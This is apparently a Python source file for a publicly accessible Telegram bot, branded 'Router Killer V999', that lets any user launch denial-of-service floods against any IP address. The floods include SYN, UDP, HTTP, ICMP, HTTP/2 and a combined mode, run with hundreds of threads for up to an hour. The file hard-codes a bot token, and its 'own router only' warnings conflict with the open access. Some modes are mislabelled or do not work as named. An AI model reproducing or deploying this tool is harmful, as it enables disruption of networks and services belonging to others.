#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
████████████████████████████████████████████████████████████████████████
█  ☠️😈💀 TELEGRAM ROUTER KILLER V999 - MODERN EDITION 💀😈☠️         █
█                                                                      █
█  [ＭＤ] [ＪＡＨＩＤ] [ＨＡＳＡＮ] [ＲＡＢＢＩ]                          █
█  💀 𝓒𝔂𝔟𝓮𝓻 𝓜𝓪𝓯𝓲𝓪 | 𝓒.𝓣.𝓜 | ︻デ═一 ████████████ 𝟭𝟬𝟬%             █
█                                                                      █
█  🌍 PUBLIC ACCESS • LIVE PROGRESS • MODERN UI                        █
█  ⚠️  ONLY FOR YOUR OWN ROUTER TESTING                                █
█                                                                      █
████████████████████████████████████████████████████████████████████████
"""

import os
import sys
import time
import random
import socket
import threading
import platform
import telebot
from telebot import types
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

# ══════════════════════════════════════════════════════════════════════════
# 🎨 কনফিগারেশন
# ══════════════════════════════════════════════════════════════════════════

BOT_TOKEN = "8820545673:AAHdLBxWuQP1qOcM0TO14Bwzi8oHZxUfKxA"
ADMIN_ID = 7095102499  # Only for stats, not for restrictions

bot = telebot.TeleBot(BOT_TOKEN)

# ══════════════════════════════════════════════════════════════════════════
# 📊 গ্লোবাল স্ট্যাটস
# ══════════════════════════════════════════════════════════════════════════

bot_stats = {
    'total_users': set(),
    'total_attacks': 0,
    'started_at': time.time()
}

# ══════════════════════════════════════════════════════════════════════════
# 📦 ডেটা স্টোরেজ
# ══════════════════════════════════════════════════════════════════════════

users = {}

def get_user(user_id):
    if user_id not in users:
        users[user_id] = {
            'running': False,
            'target': '',
            'attack_count': 0,
            'mode': '',
            'duration': 60,
            'waiting_for': None,
            'attack_thread': None,
            'engine': None,
            'start_time': 0,
            'live_message_id': None
        }
    return users[user_id]

# ══════════════════════════════════════════════════════════════════════════
# 🎨 কিবোর্ড - MODERN UI
# ══════════════════════════════════════════════════════════════════════════

def main_menu():
    """Main menu - modern design"""
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("💀 SYN FLOOD", callback_data="mode_syn"),
        types.InlineKeyboardButton("🌊 UDP TSUNAMI", callback_data="mode_udp")
    )
    kb.add(
        types.InlineKeyboardButton("🏔️ HTTP AVALANCHE", callback_data="mode_http"),
        types.InlineKeyboardButton("📡 ICMP FLOOD", callback_data="mode_icmp")
    )
    kb.add(
        types.InlineKeyboardButton("🌐 DNS AMPLIFY", callback_data="mode_dns"),
        types.InlineKeyboardButton("💥 HTTP/2 ATTACK", callback_data="mode_http2")
    )
    kb.add(
        types.InlineKeyboardButton("☠️ FULL APOCALYPSE ☠️", callback_data="mode_all")
    )
    kb.add(
        types.InlineKeyboardButton("📊 STATS", callback_data="stats"),
        types.InlineKeyboardButton("❓ HELP", callback_data="help")
    )
    kb.add(
        types.InlineKeyboardButton("🔙 MAIN MENU", callback_data="main_menu")
    )
    return kb


def target_keyboard(mode):
    """Target selection - with back button"""
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("🏠 192.168.1.1", callback_data=f"target_{mode}_192.168.1.1"),
        types.InlineKeyboardButton("🏠 192.168.0.1", callback_data=f"target_{mode}_192.168.0.1")
    )
    kb.add(
        types.InlineKeyboardButton("🏠 192.168.2.1", callback_data=f"target_{mode}_192.168.2.1"),
        types.InlineKeyboardButton("🏠 10.0.0.1", callback_data=f"target_{mode}_10.0.0.1")
    )
    kb.add(
        types.InlineKeyboardButton("🌐 172.16.0.1", callback_data=f"target_{mode}_172.16.0.1"),
        types.InlineKeyboardButton("🌐 192.168.100.1", callback_data=f"target_{mode}_192.168.100.1")
    )
    kb.add(
        types.InlineKeyboardButton("✏️ ENTER CUSTOM IP", callback_data=f"custom_ip_{mode}")
    )
    kb.add(
        types.InlineKeyboardButton("🔙 BACK TO MENU", callback_data="main_menu")
    )
    return kb


def duration_keyboard(mode, target):
    """Duration selection - with back button"""
    kb = types.InlineKeyboardMarkup(row_width=3)
    kb.add(
        types.InlineKeyboardButton("⚡ 15s", callback_data=f"dur_{mode}_{target}_15"),
        types.InlineKeyboardButton("⏱️ 30s", callback_data=f"dur_{mode}_{target}_30"),
        types.InlineKeyboardButton("⏱️ 60s", callback_data=f"dur_{mode}_{target}_60")
    )
    kb.add(
        types.InlineKeyboardButton("⏱️ 120s", callback_data=f"dur_{mode}_{target}_120"),
        types.InlineKeyboardButton("⏱️ 180s", callback_data=f"dur_{mode}_{target}_180"),
        types.InlineKeyboardButton("🔥 300s", callback_data=f"dur_{mode}_{target}_300")
    )
    kb.add(
        types.InlineKeyboardButton("⏱️ 600s", callback_data=f"dur_{mode}_{target}_600"),
        types.InlineKeyboardButton("✏️ CUSTOM", callback_data=f"custom_dur_{mode}_{target}")
    )
    kb.add(
        types.InlineKeyboardButton("🔙 BACK TO TARGETS", callback_data=f"mode_{mode}")
    )
    return kb


def attack_control_keyboard():
    """During attack - control buttons"""
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("📊 LIVE STATUS", callback_data="live_status"),
        types.InlineKeyboardButton("🔄 REFRESH", callback_data="refresh_status")
    )
    kb.add(
        types.InlineKeyboardButton("⏹️ STOP ATTACK", callback_data="stop")
    )
    return kb


def back_keyboard(callback_data="main_menu"):
    """Simple back button"""
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("🔙 BACK", callback_data=callback_data))
    return kb


def confirm_keyboard(mode, target, duration):
    """Confirmation keyboard"""
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("✅ START ATTACK", callback_data=f"start_{mode}_{target}_{duration}"),
        types.InlineKeyboardButton("❌ CANCEL", callback_data="main_menu")
    )
    return kb


# ══════════════════════════════════════════════════════════════════════════
# 🔥 অ্যাটাক ইঞ্জিন
# ══════════════════════════════════════════════════════════════════════════

class AttackEngine:
    def __init__(self):
        self.running = False
        self.attack_count = 0
        self.bytes_sent = 0
        self.lock = threading.Lock()
        self.start_time = 0
        self.peak_pps = 0

    def syn_flood(self, target, port, duration):
        """💀 SYN FLOOD"""
        timeout = time.time() + duration

        def worker():
            while time.time() < timeout and self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.1)
                    try:
                        s.connect((target, port))
                        s.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n")
                    except:
                        pass
                    s.close()
                    with self.lock:
                        self.attack_count += 1
                        self.bytes_sent += 50
                except:
                    pass

        with ThreadPoolExecutor(max_workers=500) as ex:
            for _ in range(500):
                ex.submit(worker)

    def udp_flood(self, target, port, duration):
        """🌊 UDP TSUNAMI"""
        timeout = time.time() + duration
        data = os.urandom(65507)

        def worker():
            while time.time() < timeout and self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(data, (target, port))
                    s.close()
                    with self.lock:
                        self.attack_count += 1
                        self.bytes_sent += len(data)
                except:
                    pass

        with ThreadPoolExecutor(max_workers=500) as ex:
            for _ in range(500):
                ex.submit(worker)

    def http_flood(self, target, port, duration):
        """🏔️ HTTP AVALANCHE"""
        timeout = time.time() + duration
        paths = ["/", "/admin", "/login", "/config", "/api", "/status", "/router"]
        uas = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
            "Mozilla/5.0 (Macintosh) Safari/605.1.15",
            "curl/7.68.0", "Googlebot/2.1", "bingbot/2.0"
        ]

        def worker():
            while time.time() < timeout and self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    s.connect((target, port))
                    req = f"GET {random.choice(paths)} HTTP/1.1\r\nHost: {target}\r\nUser-Agent: {random.choice(uas)}\r\nAccept: */*\r\nConnection: close\r\n\r\n"
                    s.send(req.encode())
                    s.close()
                    with self.lock:
                        self.attack_count += 1
                        self.bytes_sent += len(req)
                except:
                    pass

        with ThreadPoolExecutor(max_workers=300) as ex:
            for _ in range(300):
                ex.submit(worker)

    def icmp_flood(self, target, duration):
        """📡 ICMP FLOOD"""
        timeout = time.time() + duration
        data = os.urandom(1024)

        def worker():
            while time.time() < timeout and self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
                    s.sendto(data, (target, 0))
                    s.close()
                    with self.lock:
                        self.attack_count += 1
                        self.bytes_sent += len(data)
                except:
                    pass

        with ThreadPoolExecutor(max_workers=200) as ex:
            for _ in range(200):
                ex.submit(worker)

    def dns_amplify(self, target, duration):
        """🌐 DNS AMPLIFICATION"""
        timeout = time.time() + duration
        servers = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "9.9.9.9", "208.67.222.222"]

        def worker():
            while time.time() < timeout and self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.settimeout(0.5)
                    query = b'\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x07example\x03com\x00\x00\xff\x00\x01'
                    s.sendto(query, (random.choice(servers), 53))
                    s.close()
                    with self.lock:
                        self.attack_count += 1
                        self.bytes_sent += 50
                except:
                    pass

        with ThreadPoolExecutor(max_workers=200) as ex:
            for _ in range(200):
                ex.submit(worker)

    def http2_attack(self, target, port, duration):
        """💥 HTTP/2 ATTACK"""
        timeout = time.time() + duration

        def worker():
            while time.time() < timeout and self.running:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    s.connect((target, port))
                    s.send(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
                    for _ in range(10):
                        s.send(os.urandom(100))
                    s.close()
                    with self.lock:
                        self.attack_count += 1
                        self.bytes_sent += 1100
                except:
                    pass

        with ThreadPoolExecutor(max_workers=200) as ex:
            for _ in range(200):
                ex.submit(worker)

    def full_apocalypse(self, target, duration):
        """☠️ FULL APOCALYPSE"""
        threads = [
            threading.Thread(target=self.syn_flood, args=(target, 80, duration)),
            threading.Thread(target=self.udp_flood, args=(target, 53, duration)),
            threading.Thread(target=self.http_flood, args=(target, 80, duration)),
            threading.Thread(target=self.icmp_flood, args=(target, duration)),
        ]
        for t in threads:
            t.daemon = True
            t.start()

        timeout = time.time() + duration
        while time.time() < timeout and self.running:
            time.sleep(0.5)


# ══════════════════════════════════════════════════════════════════════════
# 🎮 কমান্ড হ্যান্ডলার
# ══════════════════════════════════════════════════════════════════════════

@bot.message_handler(commands=['start'])
def cmd_start(message):
    uid = message.from_user.id
    name = message.from_user.first_name or "User"
    get_user(uid)
    bot_stats['total_users'].add(uid)

    text = f"""
╔══════════════════════════════════════╗
║   ☠️😈💀 **ROUTER KILLER V999** 💀😈☠️   ║
╚══════════════════════════════════════╝

[ＭＤ] [ＪＡＨＩＤ] [ＨＡＳＡＮ] [ＲＡＢＢＩ]
💀 𝓒𝔂𝓫𝓮𝓻 𝓜𝓪𝓯𝓲𝓪 | 𝓒.𝓣.𝓜 | ︻デ═一 ████ 𝟏𝟎𝟎%

👋 **Welcome, {name}!**

⚡ **Features:**
• 🌍 Public Access (Everyone Welcome)
• 📊 Live Progress Tracking
• 💀 7 Attack Modes
• 🎯 Custom Target IP
• ⏱️ Custom Duration
• 🔥 Real-time Statistics

⚠️ **WARNING:** Only test YOUR OWN router!

👇 **Select attack mode:**
"""
    bot.send_message(uid, text, reply_markup=main_menu(), parse_mode='Markdown')


@bot.message_handler(commands=['menu'])
def cmd_menu(message):
    uid = message.from_user.id
    get_user(uid)
    bot.send_message(uid, "☠️ **SELECT ATTACK MODE:**", reply_markup=main_menu(), parse_mode='Markdown')


@bot.message_handler(commands=['help'])
def cmd_help(message):
    uid = message.from_user.id
    text = """
☠️ **ROUTER KILLER V999 - HELP** ☠️

**📌 Attack Modes:**
💀 SYN FLOOD - TCP connection flood
🌊 UDP TSUNAMI - Bandwidth saturation  
🏔️ HTTP AVALANCHE - Web request flood
📡 ICMP FLOOD - Ping of Death
🌐 DNS AMPLIFY - DNS amplification
💥 HTTP/2 ATTACK - Modern protocol
☠️ FULL APOCALYPSE - All combined

**🎯 How to Use:**
1. Click attack mode
2. Select target IP (or enter custom)
3. Choose duration
4. Confirm & launch!

**📊 Available Commands:**
/start - Main menu
/menu - Attack menu
/help - This help
/status - Current status
/stop - Stop attack
/stats - Bot statistics

⚠️ **Only use on YOUR OWN router!**
"""
    bot.send_message(uid, text, parse_mode='Markdown')


@bot.message_handler(commands=['status'])
def cmd_status(message):
    uid = message.from_user.id
    user = get_user(uid)

    if not user['running']:
        bot.send_message(uid, "📊 **STATUS:** Idle\n\nNo attack running.", parse_mode='Markdown')
        return

    send_live_status(uid)


@bot.message_handler(commands=['stop'])
def cmd_stop(message):
    uid = message.from_user.id
    user = get_user(uid)

    if not user['running']:
        bot.send_message(uid, "⚠️ No attack running.")
        return

    user['running'] = False
    if user['engine']:
        user['engine'].running = False

    elapsed = time.time() - user['start_time'] if user['start_time'] else 0

    bot.send_message(
        uid,
        f"╔══════════════════════════════════╗\n"
        f"║    ⏹️ **ATTACK STOPPED!**         ║\n"
        f"╚══════════════════════════════════╝\n\n"
        f"📦 **Total attacks:** {user['attack_count']:,}\n"
        f"⏱️ **Duration:** {elapsed:.1f}s\n"
        f"⚡ **Rate:** {user['attack_count']/max(elapsed, 1):,.0f}/s",
        parse_mode='Markdown'
    )


@bot.message_handler(commands=['stats'])
def cmd_stats(message):
    uid = message.from_user.id
    uptime = time.time() - bot_stats['started_at']
    hours = int(uptime // 3600)
    minutes = int((uptime % 3600) // 60)

    text = f"""
╔══════════════════════════════════╗
║      📊 **BOT STATISTICS**         ║
╚══════════════════════════════════╝

👥 **Total Users:** {len(bot_stats['total_users'])}
🎯 **Total Attacks:** {bot_stats['total_attacks']:,}
⏱️ **Uptime:** {hours}h {minutes}m
🌍 **Status:** 🟢 ONLINE

🤖 **Version:** V999 Modern
💀 **Theme:** Chinese Mafia
"""
    bot.send_message(uid, text, parse_mode='Markdown')


# ══════════════════════════════════════════════════════════════════════════
# 🎯 Callback Handler - Modern Flow
# ══════════════════════════════════════════════════════════════════════════

@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    uid = call.from_user.id
    data = call.data
    user = get_user(uid)
    bot_stats['total_users'].add(uid)

    try:
        bot.answer_callback_query(call.id)
    except:
        pass

    # ═══════════ MAIN MENU ═══════════
    if data == "main_menu":
        bot.edit_message_text(
            "☠️ **SELECT ATTACK MODE:**\n\n"
            "💀 Choose your weapon!",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=main_menu(),
            parse_mode='Markdown'
        )
        return

    # ═══════════ HELP ═══════════
    if data == "help":
        bot.edit_message_text(
            "☠️ **HELP - ROUTER KILLER V999**\n\n"
            "**🎯 How to Launch Attack:**\n"
            "1️⃣ Select attack mode\n"
            "2️⃣ Select target IP\n"
            "3️⃣ Choose duration\n"
            "4️⃣ Confirm & Launch\n\n"
            "**📊 Commands:**\n"
            "/status - Live status\n"
            "/stop - Stop attack\n"
            "/stats - Bot statistics\n\n"
            "⚠️ **Only for YOUR OWN router!**",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=back_keyboard("main_menu"),
            parse_mode='Markdown'
        )
        return

    # ═══════════ STATS ═══════════
    if data == "stats":
        uptime = time.time() - bot_stats['started_at']
        hours = int(uptime // 3600)
        minutes = int((uptime % 3600) // 60)

        bot.edit_message_text(
            f"╔══════════════════════════════╗\n"
            f"║   📊 **BOT STATISTICS**          ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"👥 Users: {len(bot_stats['total_users'])}\n"
            f"🎯 Attacks: {bot_stats['total_attacks']:,}\n"
            f"⏱️ Uptime: {hours}h {minutes}m\n"
            f"🌍 Status: 🟢 ONLINE",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=back_keyboard("main_menu"),
            parse_mode='Markdown'
        )
        return

    # ═══════════ MODE SELECTION ═══════════
    if data.startswith("mode_"):
        mode = data.replace("mode_", "")
        user['mode'] = mode

        mode_names = {
            "syn": "💀 SYN FLOOD",
            "udp": "🌊 UDP TSUNAMI",
            "http": "🏔️ HTTP AVALANCHE",
            "icmp": "📡 ICMP FLOOD",
            "dns": "🌐 DNS AMPLIFY",
            "http2": "💥 HTTP/2 ATTACK",
            "all": "☠️ FULL APOCALYPSE"
        }

        bot.edit_message_text(
            f"✅ **Mode Selected:** {mode_names.get(mode, mode)}\n\n"
            f"╔══════════════════════════════╗\n"
            f"║   🎯 **STEP 1: SELECT TARGET** ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"Choose a common router IP or enter custom:",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=target_keyboard(mode),
            parse_mode='Markdown'
        )
        return

    # ═══════════ TARGET SELECTION ═══════════
    if data.startswith("target_"):
        parts = data.split("_", 2)
        mode = parts[1]
        target = parts[2]
        user['target'] = target

        bot.edit_message_text(
            f"✅ **Mode:** {mode.upper()}\n"
            f"✅ **Target:** `{target}`\n\n"
            f"╔══════════════════════════════╗\n"
            f"║  ⏱️ **STEP 2: SELECT TIME**    ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"Choose attack duration:",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=duration_keyboard(mode, target),
            parse_mode='Markdown'
        )
        return

    # ═══════════ CUSTOM IP ═══════════
    if data.startswith("custom_ip_"):
        mode = data.replace("custom_ip_", "")
        user['waiting_for'] = f'ip_{mode}'
        user['mode'] = mode

        bot.edit_message_text(
            f"╔══════════════════════════════╗\n"
            f"║  ✏️ **ENTER CUSTOM IP**         ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"📝 Send me the target IP address:\n\n"
            f"Example: `192.168.1.1`",
            chat_id=uid,
            message_id=call.message.message_id,
            parse_mode='Markdown'
        )
        return

    # ═══════════ DURATION SELECTION ═══════════
    if data.startswith("dur_"):
        parts = data.split("_", 3)
        mode = parts[1]
        target = parts[2]
        duration = int(parts[3])

        user['duration'] = duration
        user['target'] = target
        user['mode'] = mode

        bot.edit_message_text(
            f"╔══════════════════════════════╗\n"
            f"║  ✅ **READY TO LAUNCH**         ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"🎯 **Target:** `{target}`\n"
            f"💀 **Mode:** {mode.upper()}\n"
            f"⏱️ **Duration:** {duration}s\n\n"
            f"⚠️ **Confirm attack?**",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=confirm_keyboard(mode, target, duration),
            parse_mode='Markdown'
        )
        return

    # ═══════════ CUSTOM DURATION ═══════════
    if data.startswith("custom_dur_"):
        parts = data.split("_", 3)
        mode = parts[2]
        target = parts[3]
        user['waiting_for'] = f'dur_{mode}_{target}'
        user['mode'] = mode
        user['target'] = target

        bot.edit_message_text(
            f"╔══════════════════════════════╗\n"
            f"║  ⏱️ **CUSTOM DURATION**        ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"📝 Send me the duration in seconds:\n\n"
            f"Example: `90` (90 seconds)\n\n"
            f"Range: 5-3600 seconds",
            chat_id=uid,
            message_id=call.message.message_id,
            parse_mode='Markdown'
        )
        return

    # ═══════════ START ATTACK ═══════════
    if data.startswith("start_"):
        parts = data.split("_", 3)
        mode = parts[1]
        target = parts[2]
        duration = int(parts[3])

        user['mode'] = mode
        user['target'] = target
        user['duration'] = duration

        launch_attack(uid, call.message.message_id)
        return

    # ═══════════ STOP ATTACK ═══════════
    if data == "stop":
        if not user['running']:
            bot.edit_message_text(
                "⚠️ **No attack running!**",
                chat_id=uid,
                message_id=call.message.message_id,
                reply_markup=back_keyboard("main_menu"),
                parse_mode='Markdown'
            )
            return

        user['running'] = False
        if user['engine']:
            user['engine'].running = False

        elapsed = time.time() - user['start_time'] if user['start_time'] else 0
        rate = user['attack_count'] / max(elapsed, 1)

        bot.edit_message_text(
            f"╔══════════════════════════════╗\n"
            f"║  ⏹️ **ATTACK STOPPED!**        ║\n"
            f"╚══════════════════════════════╝\n\n"
            f"📦 **Total Attacks:** {user['attack_count']:,}\n"
            f"⏱️ **Duration:** {elapsed:.1f}s\n"
            f"⚡ **Average Rate:** {rate:,.0f}/s\n\n"
            f"🎯 Target: `{user['target']}`\n"
            f"💀 Mode: {user['mode'].upper()}",
            chat_id=uid,
            message_id=call.message.message_id,
            reply_markup=back_keyboard("main_menu"),
            parse_mode='Markdown'
        )
        return

    # ═══════════ LIVE STATUS ═══════════
    if data in ["live_status", "refresh_status"]:
        if not user['running']:
            bot.answer_callback_query(call.id, "⚠️ No attack running!", show_alert=True)
            return
        send_live_status(uid, call.message.message_id)
        return


# ══════════════════════════════════════════════════════════════════════════
# 📊 Live Status Sender
# ══════════════════════════════════════════════════════════════════════════

def send_live_status(uid, message_id=None):
    """Send live attack status"""
    user = get_user(uid)
    if not user['running']:
        return

    engine = user['engine']
    if not engine:
        return

    elapsed = time.time() - user['start_time']
    remaining = max(0, user['duration'] - elapsed)
    rate = engine.attack_count / max(elapsed, 1)
    progress = min(100, (elapsed / user['duration']) * 100)

    # Progress bar
    bar_length = 20
    filled = int(bar_length * progress / 100)
    bar = '█' * filled + '░' * (bar_length - filled)

    mb_sent = engine.bytes_sent / 1024 / 1024
    mbps = (engine.bytes_sent / 1024 / 1024) / max(elapsed, 1)

    # Emoji indicator
    if rate > 5000:
        speed_emoji = "🔥🔥🔥"
    elif rate > 1000:
        speed_emoji = "🔥🔥"
    elif rate > 100:
        speed_emoji = "🔥"
    else:
        speed_emoji = "⚡"

    text = f"""
╔══════════════════════════════╗
║   ☠️ **ATTACK IN PROGRESS** ☠️  ║
╚══════════════════════════════╝

🎯 **Target:** `{user['target']}`
💀 **Mode:** {user['mode'].upper()}

**📊 Progress:**
`[{bar}] {progress:.0f}%`

**📈 Live Statistics:**
┌────────────────────────┐
│ 📦 Attacks:  {engine.attack_count:,}
│ ⚡ Rate:     {rate:,.0f}/s {speed_emoji}
│ 💾 Data:     {mb_sent:.2f} MB
│ 🌐 Bandwidth: {mbps:.2f} MB/s
│ ⏱️ Elapsed:  {elapsed:.0f}s
│ ⏳ Remaining: {remaining:.0f}s
└────────────────────────┘

🟢 **STATUS:** ATTACKING...
"""

    try:
        if message_id:
            bot.edit_message_text(
                text,
                chat_id=uid,
                message_id=message_id,
                reply_markup=attack_control_keyboard(),
                parse_mode='Markdown'
            )
        else:
            bot.send_message(
                uid,
                text,
                reply_markup=attack_control_keyboard(),
                parse_mode='Markdown'
            )
    except:
        pass


# ══════════════════════════════════════════════════════════════════════════
# 🔥 Launch Attack
# ══════════════════════════════════════════════════════════════════════════

def launch_attack(uid, message_id):
    """Launch attack with live updates"""
    user = get_user(uid)

    if user['running']:
        try:
            bot.edit_message_text(
                "⚠️ **Attack already running!**\n\nUse /stop to stop.",
                chat_id=uid,
                message_id=message_id,
                reply_markup=attack_control_keyboard(),
                parse_mode='Markdown'
            )
        except:
            pass
        return

    user['running'] = True
    user['attack_count'] = 0
    user['start_time'] = time.time()

    engine = AttackEngine()
    engine.running = True
    engine.start_time = time.time()
    user['engine'] = engine

    target = user['target']
    duration = user['duration']
    mode = user['mode']

    bot_stats['total_attacks'] += 1

    # Initial launch message
    mode_names = {
        "syn": "💀 SYN FLOOD",
        "udp": "🌊 UDP TSUNAMI",
        "http": "🏔️ HTTP AVALANCHE",
        "icmp": "📡 ICMP FLOOD",
        "dns": "🌐 DNS AMPLIFY",
        "http2": "💥 HTTP/2 ATTACK",
        "all": "☠️ FULL APOCALYPSE"
    }

    try:
        bot.edit_message_text(
            f"""
╔══════════════════════════════╗
║   🚀 **ATTACK LAUNCHED!**       ║
╚══════════════════════════════╝

🎯 **Target:** `{target}`
💀 **Mode:** {mode_names.get(mode, mode)}
⏱️ **Duration:** {duration}s

⚡ **Initializing...**
🔄 Please wait for live updates...
""",
            chat_id=uid,
            message_id=message_id,
            reply_markup=attack_control_keyboard(),
            parse_mode='Markdown'
        )
    except:
        pass

    # ═══════════ BACKGROUND ATTACK THREAD ═══════════
    def runner():
        try:
            if mode == "syn":
                engine.syn_flood(target, 80, duration)
            elif mode == "udp":
                engine.udp_flood(target, 53, duration)
            elif mode == "http":
                engine.http_flood(target, 80, duration)
            elif mode == "icmp":
                engine.icmp_flood(target, duration)
            elif mode == "dns":
                engine.dns_amplify(target, duration)
            elif mode == "http2":
                engine.http2_attack(target, 443, duration)
            else:
                engine.full_apocalypse(target, duration)
        except Exception as e:
            pass
        finally:
            user['attack_count'] = engine.attack_count

    # ═══════════ LIVE UPDATE THREAD ═══════════
    def live_updater():
        """Updates live status every 3 seconds"""
        update_count = 0
        while user['running'] and time.time() - user['start_time'] < duration:
            time.sleep(3)
            if not user['running']:
                break

            user['attack_count'] = engine.attack_count
            update_count += 1

            # Send live update every 3 seconds
            if update_count % 1 == 0:
                try:
                    send_live_status(uid, message_id)
                except:
                    pass

        # Final message
        if user['running']:
            user['running'] = False
            engine.running = False

            elapsed = time.time() - user['start_time']
            final_count = engine.attack_count
            rate = final_count / max(elapsed, 1)
            mb_sent = engine.bytes_sent / 1024 / 1024

            try:
                bot.edit_message_text(
                    f"""
╔══════════════════════════════╗
║  ✅ **ATTACK COMPLETE!**        ║
╚══════════════════════════════╝

🎯 **Target:** `{target}`
💀 **Mode:** {mode_names.get(mode, mode)}

**📊 Final Statistics:**
┌────────────────────────┐
│ 📦 Total Attacks: {final_count:,}
│ ⚡ Avg Rate:      {rate:,.0f}/s
│ 💾 Data Sent:     {mb_sent:.2f} MB
│ ⏱️ Duration:      {elapsed:.0f}s
└────────────────────────┘

🔍 **Check your router:**
`http://{target}`

🟢 Status: COMPLETED
""",
                    chat_id=uid,
                    message_id=message_id,
                    reply_markup=back_keyboard("main_menu"),
                    parse_mode='Markdown'
                )
            except:
                pass

    # Start both threads
    attack_thread = threading.Thread(target=runner, daemon=True)
    attack_thread.start()

    live_thread = threading.Thread(target=live_updater, daemon=True)
    live_thread.start()

    user['attack_thread'] = attack_thread


# ══════════════════════════════════════════════════════════════════════════
# 📨 Text Handler
# ══════════════════════════════════════════════════════════════════════════

@bot.message_handler(func=lambda m: True)
def text_handler(message):
    uid = message.from_user.id
    user = get_user(uid)
    text = message.text.strip()
    bot_stats['total_users'].add(uid)

    # ═══ CUSTOM IP INPUT ═══
    if user['waiting_for'] and user['waiting_for'].startswith('ip_'):
        mode = user['waiting_for'].replace('ip_', '')

        # Validate IP
        try:
            socket.inet_aton(text)
            user['target'] = text
            user['mode'] = mode
            user['waiting_for'] = None

            bot.send_message(
                uid,
                f"✅ **Target IP Set!**\n\n"
                f"🎯 IP: `{text}`\n"
                f"💀 Mode: {mode.upper()}\n\n"
                f"╔══════════════════════════════╗\n"
                f"║  ⏱️ **SELECT DURATION**        ║\n"
                f"╚══════════════════════════════╝\n\n"
                f"Choose attack duration:",
                reply_markup=duration_keyboard(mode, text),
                parse_mode='Markdown'
            )
        except:
            bot.send_message(
                uid,
                f"❌ **Invalid IP Address!**\n\n"
                f"Please send a valid IP like:\n"
                f"`192.168.1.1`",
                parse_mode='Markdown'
            )
        return

    # ═══ CUSTOM DURATION INPUT ═══
    if user['waiting_for'] and user['waiting_for'].startswith('dur_'):
        try:
            duration = int(text)
            if duration < 5 or duration > 3600:
                bot.send_message(
                    uid,
                    "❌ **Duration must be 5-3600 seconds!**",
                    parse_mode='Markdown'
                )
                return

            parts = user['waiting_for'].replace('dur_', '').split('_', 1)
            mode = parts[0]
            target = parts[1] if len(parts) > 1 else user['target']

            user['duration'] = duration
            user['target'] = target
            user['mode'] = mode
            user['waiting_for'] = None

            bot.send_message(
                uid,
                f"╔══════════════════════════════╗\n"
                f"║  ✅ **READY TO LAUNCH**         ║\n"
                f"╚══════════════════════════════╝\n\n"
                f"🎯 **Target:** `{target}`\n"
                f"💀 **Mode:** {mode.upper()}\n"
                f"⏱️ **Duration:** {duration}s\n\n"
                f"⚠️ **Confirm attack?**",
                reply_markup=confirm_keyboard(mode, target, duration),
                parse_mode='Markdown'
            )
        except:
            bot.send_message(
                uid,
                "❌ **Invalid number!**\n\nSend duration in seconds:",
                parse_mode='Markdown'
            )
        return

    # ═══ COMMANDS ═══
    if text.startswith('/'):
        return

    # ═══ DEFAULT ═══
    bot.send_message(
        uid,
        "❓ **Unknown command**\n\nUse /start for main menu!",
        reply_markup=main_menu(),
        parse_mode='Markdown'
    )


# ══════════════════════════════════════════════════════════════════════════
# 🚀 Main
# ══════════════════════════════════════════════════════════════════════════

if __name__ == "__main__":
    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║  ☠️😈💀 TELEGRAM ROUTER KILLER V999 💀😈☠️              ║
    ║                                                          ║
    ║  [ＭＤ] [ＪＡＨＩＤ] [ＨＡＳＡＮ] [ＲＡＢＢＩ]              ║
    ║  💀 𝓒𝔂𝓫𝓮𝓻 𝓜𝓪𝓯𝓲𝓪 | 𝓒.𝓣.𝓜 | ︻デ═一 ████ 𝟏𝟎𝟎%      ║
    ║                                                          ║
    ║  🌍 Public Access Mode                                  ║
    ║  📊 Live Progress Tracking                              ║
    ║  🎨 Modern UI                                           ║
    ║                                                          ║
    ║  ✅ Bot is running...                                   ║
    ║  📱 Send /start in Telegram                             ║
    ╚══════════════════════════════════════════════════════════╝
    """)

    try:
        bot.infinity_polling(timeout=30, long_polling_timeout=30)
    except KeyboardInterrupt:
        print("\n⏹ Bot stopped")
    except Exception as e:
        print(f"❌ Error: {e}")